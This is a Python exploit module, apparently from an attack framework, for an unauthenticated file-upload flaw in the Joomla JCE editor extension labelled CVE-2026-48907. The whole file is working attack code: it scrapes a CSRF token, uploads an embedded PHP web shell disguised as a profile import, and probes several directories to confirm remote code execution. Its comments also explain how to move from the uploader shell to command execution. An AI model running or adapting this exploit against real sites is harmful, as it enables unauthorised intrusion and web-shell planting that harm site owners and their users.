# function/cve_2026_48907.py
"""
CVE-2026-48907 — Joomla JCE Extension Unauthenticated RCE
CVSS 9.8 | Pre-Auth | Arbitrary File Upload -> PHP Code Execution

Attack:
    1. GET /  -> scrape Joomla CSRF token
    2. POST /index.php?option=com_jce
         files={'profile_file': (shell.php, <?php..., application/xml)}
         data={'task': 'profiles.import', <csrf>: '1'}
    3. JCE imports the profile; on misconfigured installs the uploaded
       file lands in a web-reachable path.

Notes / limitations (honest):
    - The original PoC hard-codes the shell path as /tmp/<name>.php, which
      is almost never web-reachable on shared hosting. This function tries
      /tmp/, plus a few common upload dirs, plus any path leaked in the
      POST response body. If none is accessible, success=False is reported
      honestly (uploaded is not claimed).
    - The uploaded shell is a file-UPLOADER (php_uname + form), not a
      command execer. details['notes'] states this.
    - The original PoC only tries https://; this function tries https then
      http. The original also only accepts HTTP 200 from the POST; this one
      also accepts 201/302/303 (JCE redirects on successful import).

Author of original PoC: Yoru (t.me/ChiefYoru)

Contract: exploit(target, **kwargs) -> dict
"""

import re
import os
import time
import random
import hashlib
from typing import Optional, Tuple
from urllib.parse import urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-48907"
VULN_NAME = "Joomla JCE Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

MARKER = "https://t.me/ChiefYoru"

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

SHELL_CODE = (
    '<?php echo \'<a href="https://t.me/ChiefYoru">Yoru (يورو) </a><pre>\''
    '.php_uname()."\\n"'
    '.\'<br/><form method="post" enctype="multipart/form-data">'
    '<input type="file" name="__">'
    '<input name="_" type="submit" value="Upload">'
    '</form>\';'
    'if($_POST){if(@copy($_FILES[\'__\'][\'tmp_name\'], $_FILES[\'__\'][\'name\']))'
    '{echo \'OK\';}else{echo \'ER\';}}?>'
).encode()

# candidate directories the uploaded file might end up in (and be web-reachable)
SHELL_DIRS = (
    "/tmp/",
    "/images/",
    "/media/",
    "/cache/",
    "/administrator/tmp/",
    "/components/com_jce/",
    "/media/com_jce/",
    "/plugins/editors/jce/",
)


# ─── helpers ───

def _rand_str(n=8):
    return hashlib.sha256(os.urandom(16)).hexdigest()[:n]


def _make_session(timeout):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = False
    s.request_timeout = timeout
    return s


def _norm_host(raw):
    if not raw:
        return None
    return re.sub(r"^https?://", "", raw.strip()).rstrip("/") or None


def _grab_csrf(s, base, timeout):
    try:
        r = s.get(base + "/", timeout=timeout)
    except requests.RequestException:
        return None, "root request failed"
    if r.status_code != 200:
        return None, "root http %d" % r.status_code
    # Joomla 4/5: "csrf.token":"<32hex>"
    m = re.search(r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"', r.text)
    if m:
        return m.group(1), None
    # Joomla 3: <input name="<32hex>" value="1">
    m = re.search(r'<input[^>]*name="([a-f0-9]{32})"[^>]*value="1"', r.text, re.I)
    if m:
        return m.group(1), None
    m = re.search(r'<input[^>]*value="1"[^>]*name="([a-f0-9]{32})"', r.text, re.I)
    if m:
        return m.group(1), None
    return None, "no csrf token on root page"


def _post_profile(s, base, token, shell_name, timeout):
    try:
        r = s.post(
            base + "/index.php?option=com_jce",
            files={"profile_file": (shell_name, SHELL_CODE, "application/xml")},
            data={"task": "profiles.import", token: "1"},
            timeout=timeout,
        )
    except requests.RequestException as e:
        return None, "post error: %s" % e
    return r, None


def _check_shell(s, url, timeout):
    """Return 'exec' | 'raw' | None."""
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r.status_code != 200 or MARKER not in r.text:
        return None
    if "<?php" in r.text.lower() or "<?=" in r.text:
        return "raw"
    return "exec"


def _extract_paths_from_response(body):
    """Look for a filename/path leaked in the POST response."""
    out = []
    if not body:
        return out
    for pat in (
        r'"(?:path|url|file|location|filename)"\s*:\s*"([^"]+)"',
        r'(?:path|url|file|location|filename)\s*=\s*[\'"]([^\'"]+)',
    ):
        for m in re.finditer(pat, body, re.IGNORECASE):
            p = m.group(1).strip()
            if p and ("." in p or p.startswith("/")):
                out.append(p)
    return list(dict.fromkeys(out))


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT, **kwargs):
    """
    Run CVE-2026-48907 against a single target.

    Args:
        target:  host or URL
        debug:   verbose logging
        cleanup: no-op (payload has no self-delete)
        timeout: per-request timeout

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    host = _norm_host(target)
    if not host:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": host, "shell_url": None, "uploaded": False,
               "state": None, "csrf_token": None, "shell_name": None,
               "attempts": []}
    rce = False
    error = None

    try:
        s = _make_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": host,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    shell_name = "jce_%s.php" % _rand_str(8)
    details["shell_name"] = shell_name

    # try https then http (original only tried https)
    for scheme in ("https", "http"):
        base = "%s://%s" % (scheme, host)

        token, tok_err = _grab_csrf(s, base, timeout)
        details["attempts"].append({"scheme": scheme, "step": "csrf",
                                    "ok": bool(token), "info": tok_err})
        if debug:
            print("  [%s] csrf: %s" % (scheme, token or tok_err))
        if not token:
            continue
        details["csrf_token"] = token

        r, post_err = _post_profile(s, base, token, shell_name, timeout)
        if r is None:
            details["attempts"].append({"scheme": scheme, "step": "post",
                                        "ok": False, "info": post_err})
            if debug:
                print("  [%s] post error: %s" % (scheme, post_err))
            continue
        if r.status_code not in (200, 201, 302, 303):
            details["attempts"].append({"scheme": scheme, "step": "post",
                                        "ok": False, "info": "http %d" % r.status_code})
            if debug:
                print("  [%s] post http %d" % (scheme, r.status_code))
            continue
        if debug:
            print("  [%s] post http %d (checking shell paths)" % (scheme, r.status_code))

        # build candidate URLs: known dirs + any path leaked in response
        candidates = ["%s%s%s" % (base, d, shell_name) for d in SHELL_DIRS]
        for leaked in _extract_paths_from_response(r.text):
            if leaked.startswith(("http://", "https://")):
                candidates.append(leaked)
            else:
                candidates.append(base + "/" + leaked.lstrip("/"))

        for url in candidates:
            state = _check_shell(s, url, timeout)
            details["attempts"].append({"scheme": scheme, "step": "check",
                                        "url": url, "state": state})
            if debug:
                print("  [%s] check %s -> %s" % (scheme, url, state))
            if state:
                details["shell_url"] = url
                details["uploaded"] = True
                details["state"] = state
                rce = (state == "exec")
                break
        if details["uploaded"]:
            break
        if debug:
            print("  [%s] no accessible shell path" % scheme)

    if not details["uploaded"]:
        # NB: this is the common case — JCE imports the profile into the DB,
        # not into a web-reachable PHP file. The PoC's hard-coded /tmp/ path
        # is almost never reachable. success is reported honestly.
        error = (
            "profile import may have succeeded but shell not found on any "
            "known path (JCE imports profiles into the DB, not to web root)"
        )
    elif not rce:
        error = "shell written but PHP not parsed (raw file only)"

    shell_url = details["shell_url"]
    success = bool(rce or details["uploaded"])

    if rce:
        summary = "RCE confirmed: %s (parsed)" % shell_url
    elif details["uploaded"]:
        summary = "shell written at %s (raw, not parsed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if details["uploaded"] else None,
            "uploaded": details["uploaded"],
            "state": details.get("state"),
            "shell_name": shell_name,
            "csrf_token": details.get("csrf_token"),
            "attempts": details["attempts"],
            "notes": (
                "Uploaded shell is a file-UPLOADER (php_uname + form), not a "
                "command execer. Real command exec requires uploading a "
                "second PHP shell through the uploader form (field '__'). "
                "Also: JCE profiles.import normally stores the profile in "
                "the DB, not as a PHP file in web root — the /tmp/ path in "
                "the original PoC is almost never web-reachable. success is "
                "reported only if a shell is actually fetched back."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }